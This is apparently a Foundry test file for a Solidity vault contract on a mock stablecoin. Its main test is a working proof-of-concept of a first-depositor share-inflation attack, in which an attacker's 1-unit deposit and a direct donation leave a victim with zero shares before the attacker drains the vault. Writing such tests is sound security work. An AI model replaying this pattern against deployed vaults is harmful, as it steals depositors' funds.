// SPDX-License-Identifier: MIT
pragma solidity 0.8.24;

import {Test} from "forge-std/Test.sol";
import {MockUSD} from "../src/MockUSD.sol";
import {DustVault, IERC20} from "../src/DustVault.sol";

contract DustVaultTest is Test {
    MockUSD usd;
    DustVault vault;

    address alice = address(0xA11CE);
    address bob = address(0xB0B);
    address attacker = address(0xBAD);

    uint256 constant ONE_USD = 1e6; // MockUSD has 6 decimals

    function setUp() public {
        usd = new MockUSD();
        vault = new DustVault(IERC20(address(usd)));

        usd.mint(alice, 10_000 * ONE_USD);
        usd.mint(bob, 10_000 * ONE_USD);
        usd.mint(attacker, 10_000 * ONE_USD);

        vm.prank(alice);
        usd.approve(address(vault), type(uint256).max);
        vm.prank(bob);
        usd.approve(address(vault), type(uint256).max);
        vm.prank(attacker);
        usd.approve(address(vault), type(uint256).max);
    }

    /// Happy path: deposit then withdraw the same amount, no loss.
    function testHonestRoundTrip() public {
        vm.startPrank(alice);
        uint256 shares = vault.deposit(1_000 * ONE_USD);
        assertEq(shares, 1_000 * ONE_USD, "bootstrap is 1:1");
        uint256 out = vault.withdraw(shares);
        vm.stopPrank();

        assertEq(out, 1_000 * ONE_USD, "alice gets her money back");
        assertEq(usd.balanceOf(alice), 10_000 * ONE_USD);
        assertEq(vault.totalAssets(), 0);
    }

    /// The bug: first-depositor share inflation.
    /// Attacker mints 1 wei of shares, donates, and the victim's deposit is rounded to 0 shares.
    function testShareInflationStealsFirstDeposit() public {
        uint256 attackerStart = usd.balanceOf(attacker);

        // 1. attacker becomes the only holder with 1 unit
        vm.prank(attacker);
        vault.deposit(1);
        assertEq(vault.totalShares(), 1);

        // 2. attacker inflates the share price by donating straight to the vault
        vm.prank(attacker);
        usd.transfer(address(vault), 1_000 * ONE_USD);

        // 3. victim deposits 1000 USD and receives 0 shares
        uint256 victimStart = usd.balanceOf(alice);
        vm.prank(alice);
        uint256 victimShares = vault.deposit(1_000 * ONE_USD);
        assertEq(victimShares, 0, "victim minted zero shares");

        // 4. attacker exits with everything
        vm.prank(attacker);
        uint256 stolen = vault.withdraw(1);

        assertEq(vault.sharesOf(alice), 0, "victim holds nothing");
        assertEq(usd.balanceOf(alice), victimStart - 1_000 * ONE_USD, "victim lost the deposit");
        assertEq(stolen, 2_000 * ONE_USD + 1, "attacker drained the vault");
        assertGt(usd.balanceOf(attacker), attackerStart, "attacker is up");
        assertEq(usd.balanceOf(attacker) - attackerStart, 1_000 * ONE_USD, "profit is the victim deposit");
    }

    /// Secondary hazard: assets that arrive while the vault has no shares are stranded.
    /// This is the "dust" case - a donation, airdrop or stray transfer cannot be claimed
    /// by anyone because there are no shares left to burn.
    function testAssetsStrandedWhenVaultEmpty() public {
        vm.startPrank(alice);
        vault.deposit(1_000 * ONE_USD);
        vault.withdraw(vault.sharesOf(alice));
        vm.stopPrank();

        assertEq(vault.totalShares(), 0, "vault is empty of shares");
        assertEq(vault.totalAssets(), 0, "and empty of assets");

        // someone (or a protocol) sends tokens to the vault afterwards
        usd.mint(address(vault), 5 * ONE_USD);

        assertEq(vault.totalAssets(), 5 * ONE_USD, "assets arrived");
        assertEq(vault.totalShares(), 0, "but nobody holds shares");
        // no share exists to redeem them: withdraw(0) pays nothing and beats forever
        assertEq(vault.previewWithdraw(0), 0, "stranded assets are unclaimable");
    }

    /// Invariant helper: the vault never pays out more than it holds.
    function testSolvencyInvariant() public {
        vm.prank(alice);
        vault.deposit(500 * ONE_USD);
        vm.prank(bob);
        vault.deposit(250 * ONE_USD);

        uint256 entitled = vault.previewWithdraw(vault.sharesOf(alice)) + vault.previewWithdraw(vault.sharesOf(bob));

        assertLe(entitled, vault.totalAssets(), "payouts never exceed assets");
    }
}
